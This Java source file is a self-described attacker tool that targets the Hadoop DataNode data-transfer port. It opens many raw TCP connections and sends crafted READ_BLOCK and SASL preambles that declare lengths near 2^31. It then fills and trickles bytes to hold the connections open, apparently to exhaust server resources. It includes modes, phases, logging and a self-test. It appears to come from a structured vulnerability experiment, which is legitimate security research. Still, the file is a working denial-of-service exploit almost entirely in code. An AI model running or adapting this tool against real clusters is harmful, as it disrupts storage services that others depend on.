// U32 attacker (design §2.5). Raw TCP client of the DataNode's data-transfer port (default 9866).
// Modes:
//   stall    (arms T, CA, CB, R0 a/b/e): 20-byte READ_BLOCK preamble (version 28, op 81, L0 = 2^31-1,
//            field 1 header L1 = 2,147,479,552, field 2 clientName S = 2,147,475,456), then X bytes of 'a'.
//   uf       (arm UF, R0 g): 00 1C 51 FF FF FF FF 07, then repeated triplets 7A 01 61 (unknown field 15, len 1, 'a').
//   complete (arm CC, R0 f): a stock-encoded READ_BLOCK (Sender.readBlock) with a complete clientName of --name-len
//            bytes, nonexistent block 1 of --bpid; then the socket is kept open.
//   fin      (arm F): a complete READ_BLOCK whose clientName (--x bytes) is streamed with hand-written lengths.
//   enc      (3-b B32-sec arm ENC): SASL step-1 stall: DE AD BE EF (SASL_TRANSFER_MAGIC_NUMBER), vintPrefixed L0 = 2^31-1,
//            field 2 payload (bytes) of length S, then X bytes of 'a' (DataTransferEncryptorMessageProto).
//   selftest: decode the preambles offline with the distribution's shaded protobuf; exit 0 if all checks pass.
// Phases: A = open connections (gap --gap s) until the cap, the first server-side close of a held or filling
//         connection (stall/uf/fin; not in complete mode), or the phase-A time cap --tcap s;
//         then either P (--post s > 0: every --post-gap s a new connection with --post-x bytes, held)
//         or a plain hold (--hold s); trickle (--trickle s; 0 = none) 1 byte to every held connection;
//         R = close every connection, observe --recover s.
// Usage: java HeaderStall --host H --port 9866 --mode stall --cap 32 --x 134217728 --gap 0.25 --trickle 20
//        --post 300 --post-gap 2 --post-x 1048576 --hold 0 --tcap 600 --recover 60 [--histo-at 1,3,6 --histo-cmd CMD]
//        [--bpid BP --name-len 1048576] [--continue-on-close 1] [--end-cmd CMD (run after P/hold, before R)] --log file.jsonl
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;

public class HeaderStall {
  static PrintWriter LOG;
  static synchronized void log(String json) { LOG.println(json); LOG.flush(); }
  static double now() { return System.currentTimeMillis() / 1000.0; }
  static String q(String s) { return "\"" + String.valueOf(s).replace("\\", "\\\\").replace("\"", "'").replace("\n", " ") + "\""; }

  static final long L0 = 2147483647L, L1 = 2147479552L, S = 2147475456L;
  static final byte[] TRIPLET = {0x7A, 0x01, 0x61};

  static void varint(ByteArrayOutputStream b, long v) {
    while (true) {
      if ((v & ~0x7FL) == 0) { b.write((int) v); return; }
      b.write((int) ((v & 0x7F) | 0x80)); v >>>= 7;
    }
  }
  static int vlen(long v) { int n = 1; while ((v & ~0x7FL) != 0) { n++; v >>>= 7; } return n; }

  static byte[] stallPreamble() {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0x00); b.write(0x1C); b.write(0x51);
    varint(b, L0);
    b.write(0x0A); varint(b, L1);
    b.write(0x12); varint(b, S);
    return b.toByteArray();
  }
  static byte[] ufPreamble() {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0x00); b.write(0x1C); b.write(0x51); varint(b, L0);
    return b.toByteArray();
  }
  static byte[] encPreamble() {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0xDE); b.write(0xAD); b.write(0xBE); b.write(0xEF);
    varint(b, L0);
    b.write(0x12); varint(b, S);
    return b.toByteArray();
  }
  static byte[] pre() { return mode.equals("uf") ? ufPreamble() : mode.equals("enc") ? encPreamble() : stallPreamble(); }
  static String hex(byte[] a) { StringBuilder s = new StringBuilder(); for (byte x : a) s.append(String.format("%02X ", x & 0xff)); return s.toString().trim(); }

  static class Conn {
    int i; String phase; Socket s; OutputStream out; volatile boolean held, closed; volatile long sent; long ufPos;
    volatile String closeHow; volatile double closeT; double t0, tFilled;
  }
  static final List<Conn> conns = Collections.synchronizedList(new ArrayList<>());
  static final AtomicInteger serverCloses = new AtomicInteger();
  static volatile boolean closing = false;
  static volatile Conn firstClosed = null;

  static String mode, host, bpid; static int port; static long nameLen; static boolean continueOnClose;
  static final byte[] BUF = new byte[1 << 20];

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int k = 0; k + 1 < a.length; k += 2) o.put(a[k].replaceFirst("^--", ""), a[k + 1]);
    mode = o.getOrDefault("mode", "stall");
    if (mode.equals("selftest")) { System.exit(Selftest.run() ? 0 : 1); }
    host = o.get("host"); port = Integer.parseInt(o.getOrDefault("port", "9866"));
    int cap = Integer.parseInt(o.getOrDefault("cap", "32"));
    long x = Long.parseLong(o.getOrDefault("x", "134217728"));
    double gap = Double.parseDouble(o.getOrDefault("gap", "0.25"));
    int trickle = Integer.parseInt(o.getOrDefault("trickle", "20"));
    int post = Integer.parseInt(o.getOrDefault("post", "0"));
    double postGap = Double.parseDouble(o.getOrDefault("post-gap", "2"));
    long postX = Long.parseLong(o.getOrDefault("post-x", "1048576"));
    int hold = Integer.parseInt(o.getOrDefault("hold", "0"));
    int tcap = Integer.parseInt(o.getOrDefault("tcap", "600"));
    int recover = Integer.parseInt(o.getOrDefault("recover", "60"));
    String histoCmd = o.getOrDefault("histo-cmd", "");
    Set<Integer> histoAt = new HashSet<>();
    for (String h : o.getOrDefault("histo-at", "").split(",")) if (!h.trim().isEmpty() && !h.trim().equals("0")) histoAt.add(Integer.parseInt(h.trim()));
    bpid = o.getOrDefault("bpid", "");
    nameLen = Long.parseLong(o.getOrDefault("name-len", "1048576"));
    continueOnClose = mode.equals("complete") || o.getOrDefault("continue-on-close", "0").equals("1");
    LOG = new PrintWriter(new FileWriter(o.get("log"), true));
    Arrays.fill(BUF, (byte) 0x61);
    log("{\"ev\":\"start\",\"t\":" + now() + ",\"mode\":" + q(mode) + ",\"cap\":" + cap + ",\"x\":" + x + ",\"gap\":" + gap
        + ",\"trickle\":" + trickle + ",\"post\":" + post + ",\"post_gap\":" + postGap + ",\"post_x\":" + postX + ",\"hold\":" + hold
        + ",\"tcap\":" + tcap + ",\"preamble\":" + q(hex(pre())) + "}");

    ScheduledExecutorService ses = Executors.newScheduledThreadPool(1);
    if (trickle > 0) {
      ses.scheduleAtFixedRate(() -> {
        int ok = 0, fail = 0; double t0 = now();
        Conn[] arr; synchronized (conns) { arr = conns.toArray(new Conn[0]); }
        for (Conn c : arr) {
          if (c.closed || !c.held) continue;
          try {
            synchronized (c) {
              int b = mode.equals("uf") ? TRIPLET[(int) (c.ufPos++ % 3)] : 0x61;
              c.out.write(b); c.out.flush(); c.sent++;
            }
            ok++;
          } catch (IOException e) { fail++; markClosed(c, "trickle-write:" + e.getMessage()); }
        }
        log("{\"ev\":\"trickle\",\"t\":" + t0 + ",\"ok\":" + ok + ",\"fail\":" + fail + "}");
      }, trickle, trickle, TimeUnit.SECONDS);
    }
    // watchdog: a fill that makes no progress for 15 min aborts the run (§2.7 per-run abort)
    final AtomicLong lastProgress = new AtomicLong(System.currentTimeMillis());
    Thread wd = new Thread(() -> {
      while (true) {
        try { Thread.sleep(5000); } catch (InterruptedException e) { return; }
        if (System.currentTimeMillis() - lastProgress.get() > 900_000L) {
          log("{\"ev\":\"abort_no_progress\",\"t\":" + now() + "}"); System.out.println("abort=no_progress"); System.exit(3);
        }
      }
    }, "watchdog");
    wd.setDaemon(true); wd.start();

    // Phase A
    double tA = now();
    String stop = "cap"; int i;
    for (i = 1; i <= cap; i++) {
      if (!continueOnClose && firstClosed != null) { stop = "server_close"; i--; break; }
      if (now() - tA > tcap) { stop = "time_cap"; i--; break; }
      open(i, "A", x, lastProgress, tA + tcap);
      if (histoAt.contains(i) && !histoCmd.isEmpty()) {
        double t0 = now();
        Process p = new ProcessBuilder("bash", "-c", histoCmd.replace("%n", String.valueOf(i))).inheritIO().start(); p.waitFor();
        log("{\"ev\":\"histo\",\"t\":" + t0 + ",\"i\":" + i + ",\"secs\":" + (now() - t0) + "}");
      }
      lastProgress.set(System.currentTimeMillis());
      Thread.sleep((long) (gap * 1000));
    }
    if (i > cap) i = cap;
    Thread.sleep(1000);
    if (stop.equals("cap") && firstClosed != null && !continueOnClose) stop = "server_close_after_cap";
    log("{\"ev\":\"phaseA_end\",\"t\":" + now() + ",\"opened\":" + i + ",\"stop\":" + q(stop) + ",\"held_open\":" + heldOpen()
        + ",\"server_closes\":" + serverCloses.get() + ",\"first_closed\":" + (firstClosed == null ? -1 : firstClosed.i)
        + ",\"first_closed_sent\":" + (firstClosed == null ? -1 : firstClosed.sent) + ",\"bytes_total\":" + bytesTotal() + "}");

    // Phase P (post-endpoint squeeze) or hold
    int j = i;
    if (post > 0) {
      double pEnd = now() + post, next = now();
      while (now() < pEnd) {
        if (now() >= next) { j++; open(j, "P", postX, lastProgress, Double.MAX_VALUE); next += postGap; lastProgress.set(System.currentTimeMillis()); }
        Thread.sleep(100);
      }
      log("{\"ev\":\"phaseP_end\",\"t\":" + now() + ",\"opened_total\":" + j + ",\"held_open\":" + heldOpen()
          + ",\"server_closes\":" + serverCloses.get() + ",\"bytes_total\":" + bytesTotal() + "}");
    } else if (hold > 0) {
      double hEnd = now() + hold;
      while (now() < hEnd) { Thread.sleep(500); lastProgress.set(System.currentTimeMillis()); }
      log("{\"ev\":\"hold_end\",\"t\":" + now() + ",\"held_open\":" + heldOpen() + ",\"server_closes\":" + serverCloses.get()
          + ",\"bytes_total\":" + bytesTotal() + "}");
    }

    String endCmd = o.getOrDefault("end-cmd", "");
    if (!endCmd.isEmpty()) {
      double t0 = now();
      Process p = new ProcessBuilder("bash", "-c", endCmd).inheritIO().start(); p.waitFor();
      log("{\"ev\":\"end_cmd\",\"t\":" + t0 + ",\"secs\":" + (now() - t0) + ",\"held_open\":" + heldOpen() + "}");
    }
    // Phase R
    closing = true;
    ses.shutdownNow();
    Conn[] arr; synchronized (conns) { arr = conns.toArray(new Conn[0]); }
    int closedHere = 0;
    for (Conn c : arr) { if (!c.closed) closedHere++; try { c.s.close(); } catch (Exception e) { } }
    log("{\"ev\":\"phaseR_closed\",\"t\":" + now() + ",\"closed_by_attacker\":" + closedHere + "}");
    lastProgress.set(System.currentTimeMillis() + recover * 1000L);
    Thread.sleep(recover * 1000L);
    String sum = "opened_A=" + i + " opened_total=" + j + " server_closes=" + serverCloses.get() + " first_closed="
        + (firstClosed == null ? -1 : firstClosed.i) + " first_closed_sent=" + (firstClosed == null ? -1 : firstClosed.sent)
        + " bytes_total=" + bytesTotal() + " stop=" + stop;
    log("{\"ev\":\"end\",\"t\":" + now() + ",\"summary\":" + q(sum) + "}");
    System.out.println(sum);
    System.exit(0);
  }

  static int heldOpen() { int c = 0; synchronized (conns) { for (Conn x : conns) if (x.held && !x.closed) c++; } return c; }
  static long bytesTotal() { long c = 0; synchronized (conns) { for (Conn x : conns) c += x.sent; } return c; }

  static void markClosed(Conn c, String how) {
    synchronized (c) {
      if (c.closed) return;
      c.closed = true; c.closeHow = how; c.closeT = now();
    }
    if (closing) return;
    serverCloses.incrementAndGet();
    if (firstClosed == null) firstClosed = c;
    log("{\"ev\":\"server_close\",\"t\":" + c.closeT + ",\"i\":" + c.i + ",\"phase\":" + q(c.phase) + ",\"held\":" + c.held
        + ",\"sent\":" + c.sent + ",\"secs_after_fill\":" + (c.tFilled > 0 ? String.format("%.3f", c.closeT - c.tFilled) : "null")
        + ",\"port\":" + (c.s == null ? -1 : c.s.getLocalPort()) + ",\"how\":" + q(how) + "}");
  }

  static void open(int i, String phase, long x, AtomicLong progress, double deadline) {
    Conn c = new Conn(); c.i = i; c.phase = phase; c.t0 = now();
    try {
      Socket s = new Socket();
      c.s = s;
      s.connect(new InetSocketAddress(host, port), 10000);
      s.setTcpNoDelay(true);
      c.out = s.getOutputStream();
      conns.add(c);
      final InputStream in = s.getInputStream();
      Thread r = new Thread(() -> {
        byte[] b = new byte[4096];
        try {
          while (true) {
            int n = in.read(b);
            if (n < 0) { markClosed(c, "eof"); return; }
            log("{\"ev\":\"bytes_from_server\",\"t\":" + now() + ",\"i\":" + c.i + ",\"n\":" + n + ",\"head\":" + q(hex(Arrays.copyOf(b, Math.min(n, 16)))) + "}");
          }
        } catch (IOException e) { markClosed(c, "read:" + e.getClass().getSimpleName() + ":" + e.getMessage()); }
      }, "reader-" + i);
      r.setDaemon(true); r.start();
      if (mode.equals("complete")) {
        sendComplete(c);
      } else if (mode.equals("fin")) {
        sendFin(c, x, progress);
      } else {
        byte[] pre = pre();
        synchronized (c) { c.out.write(pre); c.out.flush(); c.sent += pre.length; }
        long left = x;
        byte[] ub = null;
        if (mode.equals("uf")) { ub = new byte[3 << 18]; for (int k = 0; k < ub.length; k++) ub[k] = TRIPLET[k % 3]; }
        while (left > 0 && !c.closed) {
          if (now() > deadline) { log("{\"ev\":\"fill_time_cap\",\"t\":" + now() + ",\"i\":" + i + ",\"sent\":" + c.sent + "}"); break; }
          int n;
          if (mode.equals("uf")) {
            int off = (int) (c.ufPos % 3);
            n = (int) Math.min(left, ub.length - 3);
            c.out.write(ub, off, n); c.ufPos += n;
          } else {
            n = (int) Math.min(left, BUF.length);
            c.out.write(BUF, 0, n);
          }
          c.sent += n; left -= n;
          progress.set(System.currentTimeMillis());
        }
        c.out.flush();
      }
      c.tFilled = now();
      if (!c.closed) c.held = true;
      double secs = c.tFilled - c.t0;
      log("{\"ev\":\"open\",\"t\":" + c.t0 + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"port\":" + s.getLocalPort() + ",\"sent\":" + c.sent
          + ",\"fill_s\":" + String.format("%.3f", secs) + ",\"MBps\":" + String.format("%.1f", c.sent / 1e6 / Math.max(secs, 1e-3))
          + ",\"held\":" + c.held + ",\"closed\":" + c.closed + "}");
    } catch (IOException e) {
      markClosed(c, "write:" + e.getClass().getSimpleName() + ":" + e.getMessage());
      log("{\"ev\":\"fill_error\",\"t\":" + now() + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"sent\":" + c.sent + ",\"err\":" + q(e.toString()) + "}");
    } catch (Throwable e) {
      log("{\"ev\":\"open_fail\",\"t\":" + now() + ",\"i\":" + i + ",\"err\":" + q(e.toString()) + "}");
    }
  }

  // arm CC: stock Sender.readBlock (Hadoop classes loaded reflectively so the other modes need no Hadoop jars)
  static void sendComplete(Conn c) throws Exception {
    StringBuilder sb = new StringBuilder((int) nameLen);
    for (long k = 0; k < nameLen; k++) sb.append('a');
    ByteArrayOutputStream bo = new ByteArrayOutputStream();
    DataOutputStream dout = new DataOutputStream(bo);
    Complete.write(dout, bpid, sb.toString());
    dout.flush();
    byte[] msg = bo.toByteArray();
    synchronized (c) { c.out.write(msg); c.out.flush(); c.sent += msg.length; }
  }

  // arm F: complete READ_BLOCK with a streamed clientName of xf bytes
  static void sendFin(Conn c, long xf, AtomicLong progress) throws Exception {
    byte[] bh = Complete.baseHeader(bpid);
    long headerLen = 1 + vlen(bh.length) + bh.length + 1 + vlen(xf) + xf;
    long msgLen = 1 + vlen(headerLen) + headerLen + 4;
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0x00); b.write(0x1C); b.write(0x51);
    varint(b, msgLen);
    b.write(0x0A); varint(b, headerLen);
    b.write(0x0A); varint(b, bh.length); b.write(bh, 0, bh.length);
    b.write(0x12); varint(b, xf);
    byte[] pre = b.toByteArray();
    synchronized (c) { c.out.write(pre); c.sent += pre.length; }
    long left = xf;
    while (left > 0 && !c.closed) {
      int n = (int) Math.min(left, BUF.length);
      c.out.write(BUF, 0, n); c.sent += n; left -= n; progress.set(System.currentTimeMillis());
    }
    byte[] tail = {0x10, 0x00, 0x18, 0x01};
    c.out.write(tail); c.out.flush(); c.sent += tail.length;
    log("{\"ev\":\"fin_preamble\",\"i\":" + c.i + ",\"hex\":" + q(hex(pre)) + ",\"msgLen\":" + msgLen + ",\"headerLen\":" + headerLen + "}");
  }
}
